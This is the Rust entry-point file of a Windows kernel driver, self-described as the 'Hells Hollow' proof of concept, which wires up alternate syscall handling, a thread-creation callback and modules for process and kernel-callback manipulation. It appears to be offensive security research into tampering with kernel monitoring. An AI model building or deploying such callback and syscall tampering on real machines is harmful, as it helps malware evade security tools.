#![no_std]
#![allow(unused_unsafe)]
#![allow(dead_code)]
#![allow(non_snake_case)]
extern crate alloc;

#[cfg(not(test))]
extern crate wdk_panic;

use core::{
    ffi::c_void,
    ptr::null_mut,
    sync::atomic::{AtomicPtr, Ordering},
};

use alloc::boxed::Box;
use wdk::{nt_success, println};
#[cfg(not(test))]
use wdk_alloc::WdkAllocator;

#[cfg(not(test))]
#[global_allocator]
static GLOBAL_ALLOCATOR: WdkAllocator = WdkAllocator;

mod alt_syscalls;
mod callback_manipulation;
mod offsets;
mod process_manipulation;
mod thread;
mod utils;

static G_REGISTRY_PATH: AtomicPtr<UNICODE_STRING> = AtomicPtr::new(null_mut());
static G_DRIVER_START: AtomicPtr<c_void> = AtomicPtr::new(null_mut());
static G_DRIVER_END: AtomicPtr<c_void> = AtomicPtr::new(null_mut());

use wdk_sys::{
    DEVICE_OBJECT, DRIVER_OBJECT, IO_NO_INCREMENT, IRP_MJ_CLOSE, IRP_MJ_CREATE, NTSTATUS,
    PCUNICODE_STRING, PDRIVER_OBJECT, PIRP, STATUS_INVALID_BUFFER_SIZE, STATUS_SUCCESS,
    UNICODE_STRING,
    ntddk::{IofCompleteRequest, PsRemoveCreateThreadNotifyRoutine, RtlDuplicateUnicodeString},
};

use crate::{
    alt_syscalls::AltSyscalls,
    callback_manipulation::remove_process_callbacks,
    thread::{set_thread_creation_callback, thread_callback},
};

#[unsafe(export_name = "DriverEntry")]
pub unsafe extern "system" fn driver_entry(
    driver: &mut DRIVER_OBJECT,
    registry_path: PCUNICODE_STRING,
) -> NTSTATUS {
    println!("Starting Hells Hollow POC by 0xflux, https://github.com/0xflux/.");

    let init = initialise_driver(driver, registry_path);
    if init != STATUS_SUCCESS {
        return init;
    }

    let supported = unsafe { offsets::initialize() };
    if !supported {
        println!("Unsupported Windows build; process manipulation disabled.");
    }

    let start = driver.DriverStart;
    if !start.is_null() && driver.DriverSize > 0 {
        G_DRIVER_START.store(start, Ordering::SeqCst);
        let end = unsafe { (start as *mut u8).add(driver.DriverSize as usize) } as *mut c_void;
        G_DRIVER_END.store(end, Ordering::SeqCst);
    }

    AltSyscalls::initialise_for_system(driver);
    set_thread_creation_callback();

    STATUS_SUCCESS
}

fn initialise_driver(driver: &mut DRIVER_OBJECT, registry_path: PCUNICODE_STRING) -> NTSTATUS {
    if registry_path.is_null() {
        println!("Registry path was null, exiting.");
        return STATUS_INVALID_BUFFER_SIZE;
    }

    let mut dup = UNICODE_STRING::default();

    let status = unsafe { RtlDuplicateUnicodeString(1, registry_path, &mut dup) };

    if !nt_success(status) {
        return status;
    }

    let boxed = Box::new(dup);
    G_REGISTRY_PATH.store(Box::into_raw(boxed), Ordering::SeqCst);

    driver.MajorFunction[IRP_MJ_CREATE as usize] = Some(drv_create_close);
    driver.MajorFunction[IRP_MJ_CLOSE as usize] = Some(drv_create_close);
    driver.DriverUnload = Some(driver_exit);

    println!("Hells Hollow registered");

    STATUS_SUCCESS
}

extern "C" fn driver_exit(_driver: PDRIVER_OBJECT) {
    AltSyscalls::uninstall();

    let res = unsafe { PsRemoveCreateThreadNotifyRoutine(Some(thread_callback)) };
    if res != STATUS_SUCCESS {
        println!(
            "Error removing PsSetCreateProcessNotifyRoutineEx from callback routines. Error: {res}"
        );
    }

    let start = G_DRIVER_START.load(Ordering::SeqCst);
    let end = G_DRIVER_END.load(Ordering::SeqCst);

    if !start.is_null() && !end.is_null() && start < end {
        if unsafe { remove_process_callbacks(start, end) }.is_err() {
            println!("Could not clear process notify callbacks.");
        }
    }

    let ptr = G_REGISTRY_PATH.load(Ordering::SeqCst);
    if !ptr.is_null() {
        let b = unsafe { Box::from_raw(ptr) };
        drop(b);
    }

    println!("Unloaded Hells Hollow.");
}

unsafe extern "C" fn drv_create_close(_device: *mut DEVICE_OBJECT, pirp: PIRP) -> NTSTATUS {
    (unsafe { *pirp }).IoStatus.__bindgen_anon_1.Status = STATUS_SUCCESS;
    (unsafe { *pirp }).IoStatus.Information = 0;
    unsafe { IofCompleteRequest(pirp, IO_NO_INCREMENT as i8) };

    STATUS_SUCCESS
}